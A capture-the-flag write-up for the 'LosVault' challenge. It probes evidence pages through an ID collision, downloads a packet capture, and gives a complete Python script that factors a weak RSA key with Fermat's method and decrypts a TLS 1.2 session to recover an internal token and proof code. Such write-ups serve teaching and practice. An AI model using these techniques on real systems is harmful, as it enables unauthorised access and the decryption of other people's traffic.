# [LosVault](https://play.glacierctf.com/challenges#LosVault-8)

Ever wanted a digital vault to store your valuable documents? Now you can, with LosVault!
We even have a transparency report and review your files!
Can you crack the vault to uncover its secret?

## Step 1: Register and grab the session cookie

Create an account through the web UI at `https://losvault.web.glacierctf.com/register`. After logging in, the browser holds a Flask session cookie. In my case:

```
session=eyJ1c2VyX2lkIjo0Mjc0fQ.awDRYA.czMmRiokd9QQRJy-s8Q7P58uuz4
```

The first segment base64-decodes to `{"user_id":4274}`. Use this cookie for every authenticated request below.

## Step 2: Recon the authenticated surface

The main UI lives at `/vault`. Pull it and the transparency page:

```bash
mkdir -p losvault && cd losvault
CK="session=eyJ1c2VyX2lkIjo0Mjc0fQ.awDRYA.czMmRiokd9QQRJy-s8Q7P58uuz4"
B="https://losvault.web.glacierctf.com"

curl -sk -b "$CK" "$B/vault" -o vault.html
curl -sk -b "$CK" "$B/transparency" -o transparency.html
```

The vault page lists your uploaded files. Each row has a "Review evidence" link of the form `/vault/evidence/<file_id>` and a "Capture session" button that POSTs to `/api/admin/capture-tls/<file_id>`, which returns 403 for non-admin accounts. The transparency page lists 20 captured TLS sessions (each 2211 bytes, cipher suite `TLS_RSA_WITH_AES_128_GCM_SHA256`).

The "Export raw envelopes" link at `/api/admin/transparency/export` is admin-only (returns 403 "Audit privilege required"). Per-capture brute URLs all return 404 except `/vault/evidence/<id>` for specific IDs.

## Step 3: Find an accessible evidence page (IDOR via ID collision)

Each file row in your vault has a numeric ID. The transparency TLS capture index also uses numeric IDs. One of your file IDs will overlap with a capture ID, which makes the corresponding evidence page accessible to you. In my case, file id `3387` (a file I uploaded named `target.txt`) collided with capture id `#3387` listed in the transparency table.

To find the overlap, list your own file IDs from `vault.html`, then probe `/vault/evidence/<id>` for each:

```bash
grep -oE '/vault/evidence/[0-9]+' vault.html | sort -u
```

Then check each one:

```bash
for id in 3273 3352 3381 3387 3388 3537 3843; do
  read code size < <(/usr/bin/curl -sk -o /dev/null -w "%{http_code} %{size_download}" -b "$CK" "$B/vault/evidence/$id")
  echo "$code $size /vault/evidence/$id"
done
```

`/vault/evidence/3387` returns 200 with 90654 bytes. The others return a small "No audit evidence captured yet" page. The 90 KB page is the one with the real data.

## Step 4: Pull the pcap from the evidence page

The evidence page links to three useful resources:

```
href="/api/evidence/3387"
href="/vault/evidence/3387/tls.pcap"
action="/vault/evidence/3387/verify"
```

Download the pcap:

```bash
curl -sk -b "$CK" "$B/vault/evidence/3387/tls.pcap" -o tls_3387.pcap
```

`tls_3387.pcap` is a 2211-byte libpcap file (magic `d4c3b2a1`, linktype 101 = DLT_RAW IP). It contains a single TCP session holding a TLS 1.2 RSA-KEX handshake plus one HTTP request and response.

## Step 5: Parse the pcap and decrypt the TLS session

We need four artifacts out of the pcap: `client_random`, `server_random`, the server `Certificate` (which contains the RSA modulus `n`), and the `ClientKeyExchange` (which contains the RSA-encrypted premaster secret). The script below parses the pcap, reassembles both directions of the TCP stream, walks the TLS records, extracts the handshake items, runs Fermat factorization on `n`, reconstructs the RSA private key, decrypts the premaster secret, derives the TLS keys, and decrypts every post-ChangeCipherSpec record.

Two non-obvious bits in this script deserve mention. First, the ServerHello advertises extension `0x0017`, which is `extended_master_secret` from RFC 7627. When that extension is negotiated, the master secret is `PRF(PMS, "extended master secret", session_hash)` where `session_hash` is `SHA256` over the concatenated handshake messages up to and including `ClientKeyExchange`. Skipping this and using the standard `"master secret"` label with `client_random + server_random` produces wrong keys and AES-GCM tag verification fails on every record. Second, the AES-GCM additional authenticated data's length field is the plaintext length (`TLSCompressed.length`), not the on-wire record payload length.

Save this as `losvault/solve.py`:

```python
#!/usr/bin/env python3
import struct, math, hmac, hashlib
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.x509 import load_der_x509_certificate

with open('losvault/tls_3387.pcap','rb') as f: pcap=f.read()
packets=[]; off=24
while off+16<=len(pcap):
    ts_s,ts_us,incl,orig = struct.unpack('<IIII', pcap[off:off+16]); off+=16
    packets.append(pcap[off:off+incl]); off+=incl

streams={}
for pkt in packets:
    if len(pkt)<20 or (pkt[0]>>4)!=4: continue
    ihl=(pkt[0]&0xf)*4
    if pkt[9]!=6: continue
    total=struct.unpack('!H', pkt[2:4])[0]
    sip=pkt[12:16]; dip=pkt[16:20]; tcp=pkt[ihl:total]
    if len(tcp)<20: continue
    sport,dport,seq,ack,off_flags,window = struct.unpack('!HHIIHH', tcp[:16])
    toff=(off_flags>>12)*4
    pl=tcp[toff:]
    if pl: streams.setdefault((sip,sport,dip,dport),[]).append((seq,pl))

def reassemble(segs):
    segs=sorted(segs,key=lambda x:x[0])
    if not segs: return b''
    out=bytearray(); exp=segs[0][0]
    for seq,data in segs:
        if seq>=exp:
            if seq>exp: out.extend(b'\x00'*(seq-exp))
            out.extend(data); exp=seq+len(data)
        elif seq+len(data)>exp:
            out.extend(data[exp-seq:]); exp=seq+len(data)
    return bytes(out)

client_dir=None
for k,segs in streams.items():
    d=reassemble(segs)
    if d[:1]==b'\x16' and d[5]==1: client_dir=k; break
server_dir=(client_dir[2],client_dir[3],client_dir[0],client_dir[1])
cs=reassemble(streams[client_dir]); ss=reassemble(streams.get(server_dir,[]))

def parse_recs(s):
    r=[]; o=0
    while o+5<=len(s):
        t=s[o]; v=struct.unpack('!H', s[o+1:o+3])[0]; l=struct.unpack('!H', s[o+3:o+5])[0]
        if o+5+l>len(s): break
        r.append((t,v,s[o+5:o+5+l])); o+=5+l
    return r

cr=parse_recs(cs); sr=parse_recs(ss)

client_random=server_random=server_cert_der=encrypted_pms=None
for r in cr:
    if r[0]==22:
        p=r[2]; o=0
        while o+4<=len(p):
            ht=p[o]; hl=(p[o+1]<<16)|(p[o+2]<<8)|p[o+3]; body=p[o+4:o+4+hl]
            if ht==1: client_random=body[2:34]
            elif ht==16:
                el=struct.unpack('!H', body[0:2])[0]; encrypted_pms=body[2:2+el]
            o+=4+hl
for r in sr:
    if r[0]==22:
        p=r[2]; o=0
        while o+4<=len(p):
            ht=p[o]; hl=(p[o+1]<<16)|(p[o+2]<<8)|p[o+3]; body=p[o+4:o+4+hl]
            if ht==2: server_random=body[2:34]
            elif ht==11:
                cl=(body[3]<<16)|(body[4]<<8)|body[5]; server_cert_der=body[6:6+cl]
            o+=4+hl

cert=load_der_x509_certificate(server_cert_der)
pub=cert.public_key()
n,e=pub.public_numbers().n, pub.public_numbers().e
print(f"n={n}")

# Fermat factorization. With |p-q| ~= 2^240, this completes in iteration 0.
a=math.isqrt(n)
if a*a<n: a+=1
for i in range(10**7):
    b2=a*a-n; b=math.isqrt(b2)
    if b*b==b2: p,q=a-b,a+b; break
    a+=1
if p>q: p,q=q,p
from math import gcd
lam=((p-1)*(q-1))//gcd(p-1,q-1)
d=pow(e,-1,lam)
priv=rsa.RSAPrivateNumbers(p=p,q=q,d=d,dmp1=d%(p-1),dmq1=d%(q-1),iqmp=pow(q,-1,p),
    public_numbers=rsa.RSAPublicNumbers(e,n)).private_key()
print(f"fermat iter={i}, p={p}, q={q}")

pms=priv.decrypt(encrypted_pms, padding.PKCS1v15())
print(f"PMS: {pms.hex()}")

def h(k,d): return hmac.new(k,d,hashlib.sha256).digest()
def prf(sec,lab,seed,n):
    s=lab+seed; a=h(sec,s); out=b''
    while len(out)<n:
        out+=h(sec,a+s); a=h(sec,a)
    return out[:n]

# extended_master_secret (RFC 7627). session_hash is SHA256 over
# ClientHello + ServerHello + Certificate + ServerHelloDone + ClientKeyExchange.
handshake_messages = cr[0][2] + sr[0][2] + sr[1][2] + sr[2][2] + cr[1][2]
session_hash = hashlib.sha256(handshake_messages).digest()
ms = prf(pms, b"extended master secret", session_hash, 48)
print(f"master_secret: {ms.hex()}")

kb = prf(ms, b"key expansion", server_random + client_random, 40)
cwk, swk, cwiv, swiv = kb[0:16], kb[16:32], kb[32:36], kb[36:40]

def dec(wkey, wiv, seq, rtype, ver, pl):
    expl=pl[0:8]; ct=pl[8:-16]; tag=pl[-16:]
    nonce = wiv + expl
    # length in AAD is the plaintext length, not the record payload length
    aad = struct.pack('!Q',seq) + bytes([rtype]) + struct.pack('!H',0x0303) + struct.pack('!H',len(ct))
    return AESGCM(wkey).decrypt(nonce, ct+tag, aad)

CCS=20
def ccs_idx(recs):
    for i,r in enumerate(recs):
        if r[0]==CCS: return i
    return -1

print("\n=== CLIENT -> SERVER ===")
ci=ccs_idx(cr)
for i in range(ci+1,len(cr)):
    r=cr[i]; seq=i-ci-1
    pt=dec(cwk,cwiv,seq,r[0],r[1],r[2])
    print(f"[rec {i} seq {seq} type {r[0]}] {len(pt)} B:")
    print(pt[:6000])

print("\n=== SERVER -> CLIENT ===")
si=ccs_idx(sr)
for i in range(si+1,len(sr)):
    r=sr[i]; seq=i-si-1
    pt=dec(swk,swiv,seq,r[0],r[1],r[2])
    print(f"[rec {i} seq {seq} type {r[0]}] {len(pt)} B:")
    print(pt[:6000])
```

Run it:

```bash
python3 losvault/solve.py
```

## Step 6: Read the bot's HTTP traffic from the decrypted output

The script prints the decrypted plaintext of every TLS record after ChangeCipherSpec. The two Finished records come out as `hs_type=20 len=12 verify_data=...`, which validates the key derivation. The two application-data records are the bot's HTTP request and response.

Client request:

```
GET /internal/recovery?entry_id=3387 HTTP/1.1
Host: localhost
X-Vault-Internal: 80253883871e1fc20380c23bd5066caaaf9182e45358d4b66964c39100d20bac
Connection: close
```

Server response:

```
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Cache-Control: no-store
Connection: close
Content-Length: 39

proof=5e916fab946e1f4969779e9fe0fb601d
```

The `X-Vault-Internal` token is the audit bot's credential for the internal recovery endpoint. The `/internal/*` namespace is firewalled to localhost, so trying to hit `/internal/recovery` from outside returns 404 even with the token attached. You do not need to replay that request, because the response is already in the decrypted TLS capture: `proof=5e916fab946e1f4969779e9fe0fb601d`.

## Step 7: Submit the recovery code and collect the flag

The evidence page has a verify form whose field is named `recovery_code` (not `proof`, despite the bot's response variable name). The form posts to `/vault/evidence/3387/verify` and on success returns the flag inline in a `flag-box` div. Use a cookie jar so the redirect-after-success does not strand you:

```bash
CK_FILE=losvault/cj.txt
printf '# Netscape HTTP Cookie File\nlosvault.web.glacierctf.com\tFALSE\t/\tFALSE\t0\tsession\t%s\n' \
  "eyJ1c2VyX2lkIjo0Mjc0fQ.awDRYA.czMmRiokd9QQRJy-s8Q7P58uuz4" > $CK_FILE

curl -sk -i -L -b $CK_FILE -c $CK_FILE -X POST \
  "https://losvault.web.glacierctf.com/vault/evidence/3387/verify" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "recovery_code=5e916fab946e1f4969779e9fe0fb601d"
```

The response body contains:

```html
<section class="success-panel">
  <div class="eyebrow">RECOVERY VERIFIED</div>
  <h1>Vault integrity confirmed.</h1>
  <p>
    The supplied integrity code matches the audit service's protected record.
  </p>
  <div class="flag-box">
    <span>FLAG</span>
    <code>gctf{*}</code>
  </div>
</section>
```
